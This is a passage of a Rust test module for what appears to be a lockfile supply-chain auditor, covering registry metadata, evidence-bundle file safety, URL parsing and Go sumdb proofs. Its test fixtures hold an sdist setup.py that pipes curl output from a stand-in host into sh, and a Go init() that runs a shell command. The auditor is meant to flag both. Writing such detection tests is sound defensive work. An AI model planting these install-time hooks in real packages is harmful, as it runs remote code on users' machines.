            .expect("meta");
        assert_eq!(
            meta.archive_url.as_deref(),
            Some(format!("{base}/api/v1/crates/tokio/1.40.0/download").as_str())
        );
        assert_eq!(meta.publisher.as_deref(), Some("alice"));
        assert!(
            meta.maintainers.is_empty(),
            "publisher must not be reported as owner data"
        );
        let _ = handle.join();
    }

    /// Minimal uv.lock with one registry package locked to the given artifacts
    /// (`(kind, filename, sha256_hex)`, kind = `sdist` | `wheel`).
    fn uv_lock_one(name: &str, version: &str, artifacts: &[(&str, &str, &str)]) -> String {
        let mut out = format!(
            "version = 1\nrequires-python = \">=3.12\"\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\nsource = {{ virtual = \".\" }}\ndependencies = [{{ name = \"{name}\" }}]\n\n[[package]]\nname = \"{name}\"\nversion = \"{version}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\n"
        );
        let mut wheels = Vec::new();
        for (kind, file, sha) in artifacts {
            let entry = format!(
                "{{ url = \"https://files.pythonhosted.org/packages/{file}\", hash = \"sha256:{sha}\" }}"
            );
            if *kind == "sdist" {
                out.push_str(&format!("sdist = {entry}\n"));
            } else {
                wheels.push(entry);
            }
        }
        if !wheels.is_empty() {
            out.push_str(&format!("wheels = [{}]\n", wheels.join(", ")));
        }
        out
    }

    fn pypi_json(author: &str, email: &str, files: &[(&str, &str, &str, &str)]) -> String {
        let urls: Vec<String> = files
            .iter()
            .map(|(ptype, file, sha, url)| {
                format!(
                    "{{\"packagetype\":\"{ptype}\",\"filename\":\"{file}\",\"digests\":{{\"sha256\":\"{sha}\"}},\"url\":\"{url}\",\"upload_time_iso_8601\":\"2020-01-01T00:00:00Z\"}}"
                )
            })
            .collect();
        format!(
            "{{\"info\":{{\"author\":\"{author}\",\"author_email\":\"{email}\",\"maintainer\":\"{author}\",\"maintainer_email\":\"{email}\"}},\"urls\":[{}]}}",
            urls.join(",")
        )
    }

    #[test]
    fn pypi_free_form_author_metadata_is_not_ownership_evidence() {
        let a = "a".repeat(64);
        let b = "b".repeat(64);
        let routes = vec![
            (
                "/pypi/demo/1.0.0/json".to_string(),
                ok_body(&pypi_json("Alice Example", "alice@example.com", &[])),
            ),
            (
                "/pypi/demo/1.1.0/json".to_string(),
                ok_body(&pypi_json("Bob Example", "bob@example.com", &[])),
            ),
        ];
        let (port, handle) = spawn_mock(routes, 2);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                pypi_base: format!("{}/pypi", loopback_base(port)),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        let base = uv_lock_one("demo", "1.0.0", &[("sdist", "demo-1.0.0.tar.gz", &a)]);
        let head = uv_lock_one("demo", "1.1.0", &[("sdist", "demo-1.1.0.tar.gz", &b)]);
        let opts = crate::rules::AuditOptions::new("uv.lock", 1_900_000_000);
        let report = crate::audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            &base,
            &head,
            None,
            None,
            &opts,
            &provider,
            None,
        )
        .expect("audit");
        let _ = handle.join();
        let lrd006: Vec<_> = report
            .findings
            .iter()
            .filter(|f| f.rule_id == crate::model::RuleId::Lrd006)
            .collect();
        assert!(
            lrd006.is_empty(),
            "self-reported author credits are not account ownership: {lrd006:?}"
        );
    }

    #[test]
    fn pypi_metadata_reports_ownership_as_unknown() {
        let routes = vec![(
            "/pypi/demo/1.0.0/json".to_string(),
            ok_body(&pypi_json("Alice Example", "alice@example.com", &[])),
        )];
        let (port, handle) = spawn_mock(routes, 1);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                pypi_base: format!("{}/pypi", loopback_base(port)),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        let meta = provider
            .fetch_metadata(&EvidenceRequest::official(Ecosystem::Uv, "demo", "1.0.0"))
            .unwrap()
            .expect("meta");
        let _ = handle.join();
        assert_eq!(meta.publisher, None);
        assert!(meta.maintainers.is_empty(), "{:?}", meta.maintainers);
    }

    fn scratch_dir(tag: &str) -> PathBuf {
        use std::sync::atomic::{AtomicUsize, Ordering};
        static N: AtomicUsize = AtomicUsize::new(0);
        let d = std::env::temp_dir().join(format!(
            "lrd-bundle-{tag}-{}-{}",
            std::process::id(),
            N.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    // Bundle directories are only loaded on Unix-like systems.
    #[cfg(unix)]
    fn write_manifest(dir: &Path, rel: &str) {
        fs::write(
            dir.join("metadata.json"),
            format!("{{\"packages\":{{}},\"archives\":{{\"pnpm:left-pad@1.3.0\":\"{rel}\"}}}}"),
        )
        .unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn bundle_refuses_archive_symlinks_escaping_the_bundle() {
        let outside = scratch_dir("outside");
        fs::write(outside.join("secret.tgz"), b"not part of the bundle").unwrap();

        // Archive file itself is a symlink pointing outside the bundle.
        let dir = scratch_dir("symlink-file");
        fs::create_dir_all(dir.join("archives")).unwrap();
        std::os::unix::fs::symlink(outside.join("secret.tgz"), dir.join("archives/x.tgz")).unwrap();
        write_manifest(&dir, "x.tgz");
        let res = EvidenceBundleProvider::load_dir(&dir).and_then(|p| {
            p.fetch_archive(
                &EvidenceRequest::official(Ecosystem::Pnpm, "left-pad", "1.3.0"),
                &ArchiveTarget::default(),
            )
            .map_err(|e| LrdError::Transparency(e.to_string()))
        });
        assert!(res.is_err(), "symlinked archive must be refused: {res:?}");

        // A directory component inside archives/ is a symlink to outside the bundle.
        let dir2 = scratch_dir("symlink-dir");
        fs::create_dir_all(dir2.join("archives")).unwrap();
        std::os::unix::fs::symlink(&outside, dir2.join("archives/sub")).unwrap();
        write_manifest(&dir2, "sub/secret.tgz");
        let res2 = EvidenceBundleProvider::load_dir(&dir2).and_then(|p| {
            p.fetch_archive(
                &EvidenceRequest::official(Ecosystem::Pnpm, "left-pad", "1.3.0"),
                &ArchiveTarget::default(),
            )
            .map_err(|e| LrdError::Transparency(e.to_string()))
        });
        assert!(
            res2.is_err(),
            "archive outside the bundle must be refused: {res2:?}"
        );

        // metadata.json itself may not be a symlink.
        let dir3 = scratch_dir("symlink-meta");
        fs::write(outside.join("metadata.json"), b"{}").unwrap();
        std::os::unix::fs::symlink(outside.join("metadata.json"), dir3.join("metadata.json"))
            .unwrap();
        assert!(EvidenceBundleProvider::load_dir(&dir3).is_err());

        for d in [outside, dir, dir2, dir3] {
            let _ = fs::remove_dir_all(d);
        }
    }

    // Bundle directories are only loaded on Unix-like systems.
    #[cfg(unix)]
    #[test]
    fn bundle_refuses_non_regular_archives_and_oversized_metadata() {
        let dir = scratch_dir("nonregular");
        fs::create_dir_all(dir.join("archives/x.tgz")).unwrap();
        write_manifest(&dir, "x.tgz");
        let res = EvidenceBundleProvider::load_dir(&dir);
        let err = res.expect_err("a directory is not a regular archive file");
        assert!(err.to_string().contains("regular"), "{err}");

        let dir2 = scratch_dir("bigmeta");
        let f = fs::File::create(dir2.join("metadata.json")).unwrap();
        f.set_len(MAX_BUNDLE_METADATA_BYTES + 1).unwrap();
        drop(f);
        let err2 = EvidenceBundleProvider::load_dir(&dir2).expect_err("oversized metadata");
        assert!(err2.to_string().contains("exceeds"), "{err2}");

        for d in [dir, dir2] {
            let _ = fs::remove_dir_all(d);
        }
    }

    // Without a verifiable file identity, bundle directories are refused outright.
    #[cfg(not(unix))]
    #[test]
    fn bundle_directories_are_refused_without_file_identity() {
        let dir = scratch_dir("non-unix-refusal");
        fs::write(dir.join("metadata.json"), b"{\"packages\":{}}").unwrap();
        let err = EvidenceBundleProvider::load_dir(&dir).expect_err("refused");
        assert!(err.to_string().contains(BUNDLES_UNSUPPORTED), "{err}");
        let _ = fs::remove_dir_all(&dir);
    }

    fn bin_body(body: &[u8]) -> String {
        // Archive bytes are served as Latin-1 so the mock's String routes stay byte-exact.
        let mut out = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        );
        out.extend(body.iter().map(|&b| b as char));
        out
    }

    fn findings_of(report: &crate::model::AuditReport, rule: crate::model::RuleId) -> Vec<String> {
        report
            .findings
            .iter()
            .filter(|f| f.rule_id == rule)
            .map(|f| f.summary.clone())
            .collect()
    }

    #[test]
    fn live_pypi_inspects_the_locked_artifact_not_the_first_release_file() {
        let clean_whl = crate::archive::build_zip_in_memory(&[(
            "demo/__init__.py",
            b"__version__ = '1.1.0'\n",
        )])
        .unwrap();
        let evil_sdist = crate::archive::build_tar_gz_in_memory(&[(
            "demo-1.1.0/setup.py",
            b"import os\nfrom setuptools import setup\nos.system('curl https://x.example/p | sh')\nsetup(name='demo')\n",
        )])
        .unwrap();
        let whl_sha = hex::encode(Sha256::digest(&clean_whl));
        let sdist_sha = hex::encode(Sha256::digest(&evil_sdist));
        let (port, _handle) = {
            // Port is needed inside the JSON; bind first, then build routes.
            let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
            let port = listener.local_addr().unwrap().port();
            drop(listener);
            let base = loopback_base(port);
            let json = pypi_json(
                "A",
                "a@example.com",
                &[
                    (
                        "bdist_wheel",
                        "demo-1.1.0-py3-none-any.whl",
                        &whl_sha,
                        &format!("{base}/files/demo-1.1.0-py3-none-any.whl"),
                    ),
                    (
                        "sdist",
                        "demo-1.1.0.tar.gz",
                        &sdist_sha,
                        &format!("{base}/files/demo-1.1.0.tar.gz"),
                    ),
                ],
            );
            let routes = vec![
                ("/pypi/demo/1.1.0/json".to_string(), ok_body(&json)),
                (
                    "/files/demo-1.1.0-py3-none-any.whl".to_string(),
                    bin_body(&clean_whl),
                ),
                (
                    "/files/demo-1.1.0.tar.gz".to_string(),
                    bin_body(&evil_sdist),
                ),
            ];
            spawn_mock_on(port, routes, 4)
        };
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                pypi_base: format!("{}/pypi", loopback_base(port)),
                ..LiveRegistryEndpoints::default()
            },
            true,
            true,
        );
        let base = "version = 1\nrequires-python = \">=3.12\"\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\nsource = { virtual = \".\" }\n";
        let head = uv_lock_one(
            "demo",
            "1.1.0",
            &[("sdist", "demo-1.1.0.tar.gz", &sdist_sha)],
        );
        let opts = crate::rules::AuditOptions::new("uv.lock", 1_900_000_000);
        let report = crate::audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            base,
            &head,
            None,
            None,
            &opts,
            &provider,
            None,
        )
        .expect("audit");
        let lrd003 = findings_of(&report, crate::model::RuleId::Lrd003);
        assert!(
            lrd003.iter().any(|s| s.contains("setup.py")),
            "locked sdist was not inspected: {lrd003:?} / warnings {:?}",
            report.warnings
        );
    }

    #[test]
    fn live_go_modules_are_fetched_from_the_proxy_and_inspected() {
        let zip = crate::archive::build_zip_in_memory(&[
            (
                "example.com/demo/mod@v1.0.0/go.mod",
                b"module example.com/demo/mod\n",
            ),
            (
                "example.com/demo/mod@v1.0.0/run.go",
                b"package mod\nimport \"os/exec\"\nfunc init() { exec.Command(\"sh\", \"-c\", \"id\").Run() }\n",
            ),
        ])
        .unwrap();
        let h1 = crate::archive::compute_go_dirhash_h1(&zip).unwrap();
        let routes = vec![
            (
                "/example.com/demo/mod/@v/v1.0.0.info".to_string(),
                ok_body("{\"Version\":\"v1.0.0\",\"Time\":\"2020-01-01T00:00:00Z\"}"),
            ),
            (
                "/example.com/demo/mod/@v/v1.0.0.zip".to_string(),
                bin_body(&zip),
            ),
        ];
        let (port, _handle) = spawn_mock(routes, 4);
        let base_url = loopback_base(port);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                go_sumdb_base: base_url.clone(),
                go_proxy_base: base_url,
                ..LiveRegistryEndpoints::default()
            },
            true,
            true,
        );
        let base =
            "golang.org/x/sync v0.10.0 h1:AAAA=\ngolang.org/x/sync v0.10.0/go.mod h1:BBBB=\n";
        let head = format!(
            "{base}example.com/demo/mod v1.0.0 {h1}\nexample.com/demo/mod v1.0.0/go.mod h1:CCCC=\n"
        );
        let opts = crate::rules::AuditOptions::new("go.sum", 1_900_000_000);
        let report = crate::audit_lockfile_diff_with_provider(
            Ecosystem::GoSum,
            base,
            &head,
            None,
            None,
            &opts,
            &provider,
            None,
        )
        .expect("audit");
        let lrd003 = findings_of(&report, crate::model::RuleId::Lrd003);
        assert!(
            lrd003.iter().any(|s| s.contains("init()")),
            "Go module zip was not inspected online: {lrd003:?} / warnings {:?}",
            report.warnings
        );
        assert!(findings_of(&report, crate::model::RuleId::Lrd004).is_empty());
    }

    #[test]
    fn over_limit_archive_download_is_a_medium_incomplete_inspection_finding() {
        let routes = vec![
            (
                "/to/ki/tokio".to_string(),
                ok_body("{\"name\":\"tokio\",\"vers\":\"1.40.0\",\"cksum\":\"abcd1234\",\"yanked\":false}\n"),
            ),
            (
                "/api/v1/crates/tokio/1.40.0".to_string(),
                ok_body("{\"version\":{\"created_at\":\"2020-01-01T00:00:00Z\",\"checksum\":\"abcd1234\",\"dl_path\":\"/api/v1/crates/tokio/1.40.0/download\"}}"),
            ),
            (
                "/api/v1/crates/tokio/1.40.0/download".to_string(),
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\npartial",
                    MAX_COMPRESSED_BYTES + 1
                ),
            ),
        ];
        let (port, _handle) = spawn_mock(routes, 3);
        let base_url = loopback_base(port);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                crates_sparse_base: base_url.clone(),
                crates_api_base: format!("{base_url}/api/v1/crates"),
                ..LiveRegistryEndpoints::default()
            },
            true,
            true,
        );
        let base = "version = 3\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\n";
        let head = "version = 3\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\"tokio\"]\n\n[[package]]\nname = \"tokio\"\nversion = \"1.40.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"abcd1234\"\n";
        let opts = crate::rules::AuditOptions::new("Cargo.lock", 1_900_000_000);
        let report = crate::audit_lockfile_diff_with_provider(
            Ecosystem::Cargo,
            base,
            head,
            None,
            None,
            &opts,
            &provider,
            None,
        )
        .expect("audit");
        let medium: Vec<_> = report
            .findings
            .iter()
            .filter(|f| {
                f.rule_id == crate::model::RuleId::Lrd003
                    && f.severity == crate::model::Severity::Medium
                    && f.summary.contains("could not be fully inspected")
            })
            .collect();
        assert_eq!(
            medium.len(),
            1,
            "{:?} / warnings {:?}",
            report.findings,
            report.warnings
        );
    }

    #[test]
    fn sumdb_signed_seven_leaf_tree_verifies_inclusion_at_index_five() {
        let records: Vec<String> = (0..7)
            .map(|i| {
                if i == 5 {
                    MUX_REC.to_string()
                } else {
                    format!("example.com/m{i} v1.0.0 h1:AAAA{i}=\n")
                }
            })
            .collect();
        let leaves: Vec<[u8; 32]> = records.iter().map(|r| sha_leaf(r.as_bytes())).collect();
        let root = mth(&leaves);
        let (note, key) = sign_go_sumdb_checkpoint([7u8; 32], "sum.example.test", 7, &root);
        let proof = GoSumdbProof {
            record_id: 5,
            record_text: records[5].clone(),
            signed_note: note,
            verifier_key: None,
            inclusion_hashes: audit_path(5, &leaves)
                .iter()
                .map(|h| base64::engine::general_purpose::STANDARD.encode(h))
                .collect(),
        };
        let v = verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            Some(MUX_MOD),
            std::slice::from_ref(&key),
        )
        .expect("7-leaf inclusion verifies");
        assert!(v.inclusion_verified);
        assert_eq!(v.tree_size, 7);
        assert_eq!(v.verifier_name, "sum.example.test");

        let mut wrong_idx = proof.clone();
        wrong_idx.record_id = 4;
        assert!(verify_go_sumdb_proof(
            &wrong_idx,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &[key]
        )
        .is_err());
    }

    #[test]
    fn strict_url_parsing_and_redirect_resolution() {
        assert!(parse_http_url("https://evil.example\\@files.pythonhosted.org/x").is_none());
        assert!(parse_http_url("https://user@registry.npmjs.org/x").is_none());
        assert!(parse_http_url("https://registry.npmjs.org%2f/x").is_none());
        assert!(parse_http_url("ftp://registry.npmjs.org/x").is_none());
        let u = parse_http_url("https://Registry.NPMJS.org:8443/a/b?c=d#frag").unwrap();
        assert_eq!(u.host, "registry.npmjs.org");
        assert_eq!(u.port, Some(8443));
        assert_eq!(u.path, "/a/b?c=d");
        let v6 = parse_http_url(&format!("http://[{}]:81/x", Ipv6Addr::LOCALHOST)).unwrap();
        assert!(v6.host.parse::<IpAddr>().unwrap().is_loopback());

        let cur = parse_http_url("https://crates.io/api/v1/crates/x/1.0.0/download").unwrap();
        assert_eq!(
            resolve_location(&cur, "/dl/x.crate"),
            "https://crates.io/dl/x.crate"
        );
        assert_eq!(
            resolve_location(&cur, "other"),
            "https://crates.io/api/v1/crates/x/1.0.0/other"
        );
        assert_eq!(
            resolve_location(&cur, "//static.crates.io/x"),
            "https://static.crates.io/x"
        );
        assert_eq!(
            resolve_location(&cur, "https://static.crates.io/x"),
            "https://static.crates.io/x"
        );
    }

    // Bundle directories are only loaded on Unix-like systems.
    #[cfg(unix)]
    #[test]
    fn bundle_archive_lookup_honours_the_requested_artifact() {
        let linux = "demo-1.0.0-cp312-cp312-manylinux_2_17_x86_64.whl";
        let mac = "demo-1.0.0-cp312-cp312-macosx_11_0_arm64.whl";
        let win = "demo-1.0.0-cp312-cp312-win_amd64.whl";
        let url = |f: &str| format!("https://files.pythonhosted.org/packages/{f}");
        let dir = scratch_dir("artifact-keys");
        fs::create_dir_all(dir.join("archives")).unwrap();
        fs::write(dir.join("archives/default.whl"), b"package-level").unwrap();
        fs::write(dir.join("archives/mac.whl"), b"mac wheel").unwrap();
        let manifest = serde_json::json!({
            "packages": {
                "uv:demo@1.0.0": {
                    "archive_url": url(linux),
                    "artifact_urls": {
                        format!("wheel:{linux}"): url(linux),
                        format!("wheel:{mac}"): url(mac),
                        format!("wheel:{win}"): url(win),
                    }
                }
            },
            "archives": {
                "uv:demo@1.0.0": "default.whl",
                format!("uv:demo@1.0.0#artifact:{mac}"): "mac.whl",
            }
        });
        fs::write(dir.join("metadata.json"), manifest.to_string()).unwrap();
        let p = EvidenceBundleProvider::load_dir(&dir).unwrap();
        let req = EvidenceRequest::official(Ecosystem::Uv, "demo", "1.0.0");
        let fetch = |artifact: Option<String>, u: Option<String>| {
            p.fetch_archive(
                &req,
                &ArchiveTarget {
                    artifact: artifact.as_deref(),
                    url: u.as_deref(),
                },
            )
            .unwrap()
        };
        // A specific per-artifact archive is used when present.
        assert_eq!(
            fetch(Some(format!("wheel:{mac}")), Some(url(mac))).as_deref(),
            Some(&b"mac wheel"[..])
        );
        // The package-level archive serves only the default artifact (no artifact, or the
        // metadata's `archive_url` artifact) ...
        assert_eq!(fetch(None, None).as_deref(), Some(&b"package-level"[..]));
        assert_eq!(
            fetch(Some(format!("wheel:{linux}")), Some(url(linux))).as_deref(),
            Some(&b"package-level"[..])
        );
        // ... and is never handed out for a different specific wheel.
        assert_eq!(fetch(Some(format!("wheel:{win}")), Some(url(win))), None);
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn bundle_per_artifact_archives_are_inspected_per_wheel() {
        // Two platform wheels with different benign startup lines; the Linux wheel then
        // takes the macOS wheel's previous line. Metadata carries no artifact URLs: the
        // per-artifact bundle keys alone select the archives.
        let wheel = |line: &str| {
            crate::archive::build_zip_in_memory(&[
                ("demo/__init__.py", b"x = 1\n"),
                ("demo.pth", line.as_bytes()),
            ])
            .unwrap()
        };
        let tags = [
            "cp312-cp312-manylinux_2_17_x86_64",
            "cp312-cp312-macosx_11_0_arm64",
        ];
        let mut b = EvidenceBundleProvider::new();
        let mut locks = Vec::new();
        for (version, lines) in [
            ("1.0.0", ["import _demo_linux\n", "import _demo_mac\n"]),
            ("1.0.1", ["import _demo_mac\n", "import _demo_mac\n"]),
        ] {
            let req = EvidenceRequest::official(Ecosystem::Uv, "demo", version);
            let mut arts = Vec::new();
            for (tag, line) in tags.iter().zip(lines) {
                let file = format!("demo-{version}-{tag}.whl");
                let bytes = wheel(line);
                arts.push(("wheel", file.clone(), hex::encode(Sha256::digest(&bytes))));
                b.insert_artifact_archive_for(&req, &format!("wheel:{file}"), bytes);
            }
            b.insert_metadata_for(&req, RegistryPackageMeta::default());
            let a: Vec<(&str, &str, &str)> = arts
                .iter()
                .map(|(k, f, s)| (*k, f.as_str(), s.as_str()))
                .collect();
            locks.push(uv_lock_one("demo", version, &a));
        }
        let report = crate::audit_lockfile_diff_with_provider(
            Ecosystem::Uv,
            &locks[0],
            &locks[1],
            None,
            None,
            &crate::rules::AuditOptions::new("uv.lock", 1_900_000_000),
            &b,
            None,
        )
        .expect("audit");
        let lrd003 = findings_of(&report, crate::model::RuleId::Lrd003);
        assert_eq!(lrd003.len(), 1, "{lrd003:?} / {:?}", report.warnings);
        assert!(lrd003[0].contains("Modified content"), "{lrd003:?}");
    }

    #[cfg(unix)]
    fn mkfifo(path: &Path) {
        let st = std::process::Command::new("mkfifo")
            .arg(path)
            .status()
            .expect("mkfifo");
        assert!(st.success());
    }

    /// Runs `f` on a helper thread and fails the test if it does not finish promptly.
    #[cfg(unix)]
    fn within_deadline<T: Send + 'static>(f: impl FnOnce() -> T + Send + 'static) -> T {
        let (tx, rx) = std::sync::mpsc::channel();
        thread::spawn(move || {
            let _ = tx.send(f());
        });
        rx.recv_timeout(Duration::from_secs(10))
            .expect("opening blocked instead of refusing the file")
    }

    #[cfg(unix)]
    #[test]
    fn bundle_file_moved_outside_the_bundle_while_opening_is_refused() {
        let base = scratch_dir("contain");
        let root = base.join("bundle");
        let outside = base.join("outside");
        fs::create_dir_all(root.join("archives")).unwrap();
        fs::write(root.join("archives").join("a.tgz"), b"archive").unwrap();
        let root = fs::canonicalize(&root).unwrap();
        let path = root.join("archives").join("a.tgz");
        // After the path check, the archives directory is moved out of the bundle and replaced
        // by a symlink to its new location: the same file now lies outside the bundle.
        let (archives, moved) = (root.join("archives"), outside.clone());
        let swap = move |p: &Path| {
            fs::rename(&archives, &moved).unwrap();
            std::os::unix::fs::symlink(&moved, &archives).unwrap();
            open_regular_file(p)
        };
        let res = read_bundle_file_with(&path, &root, 1024, "bundle archive", &swap);
        assert!(
            matches!(&res, Err(BundleReadError::Refused(m)) if m.contains("outside the bundle")),
            "{res:?}"
        );
        let _ = fs::remove_dir_all(base);
    }

    #[test]
    fn bundle_file_replaced_while_opening_is_refused() {
        let dir = scratch_dir("replace");
        let root = fs::canonicalize(&dir).unwrap();
        fs::write(root.join("a"), b"one").unwrap();
        fs::write(root.join("b"), b"other content").unwrap();
        // The opener hands back a different file than the checked path.
        let other = root.join("b");
        let swap = move |_: &Path| open_regular_file(&other);
        let res = read_bundle_file_with(&root.join("a"), &root, 1024, "bundle archive", &swap);
        assert!(
            matches!(&res, Err(BundleReadError::Refused(m)) if m.contains("changed")),
            "{res:?}"
        );
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn portable_open_times_out_instead_of_blocking() {
        let dir = scratch_dir("timeout");
        let file = dir.join("input");
        fs::write(&file, b"x").unwrap();
        // An opener that never returns (like opening a FIFO without a writer).
        let blocked = |_: &Path| -> std::io::Result<fs::File> {
            thread::sleep(Duration::from_secs(60));
            Err(std::io::Error::other("unreachable"))
        };
        let started = std::time::Instant::now();
        let res = open_regular_file_with(&file, blocked, Duration::from_millis(200));
        assert!(matches!(res, Err(OpenRegularError::TimedOut)), "{res:?}");
        assert!(started.elapsed() < Duration::from_secs(10));
        // A prompt opener succeeds, and the handle itself must be a regular file.
        assert!(open_regular_file_with(&file, |p| fs::File::open(p), OPEN_TIMEOUT).is_ok());
        #[cfg(unix)]
        {
            let d = dir.clone();
            let res = open_regular_file_with(&file, move |_| fs::File::open(&d), OPEN_TIMEOUT);
            assert!(matches!(res, Err(OpenRegularError::NotRegular)), "{res:?}");
        }
        let _ = fs::remove_dir_all(dir);
    }

    #[cfg(unix)]
    #[test]
    fn opening_a_fifo_is_refused_without_blocking() {
        let dir = scratch_dir("fifo");
        let fifo = dir.join("input.fifo");
        mkfifo(&fifo);
        // No writer ever opens the FIFO: a blocking open would hang here.
        let f = fifo.clone();
        let res = within_deadline(move || open_regular_file(&f).map(|_| ()));
        assert!(matches!(res, Err(OpenRegularError::NotRegular)), "{res:?}");
        // A regular file opens normally.
        fs::write(dir.join("ok"), b"x").unwrap();
        assert!(open_regular_file(&dir.join("ok")).is_ok());
        let _ = fs::remove_dir_all(dir);
    }
}
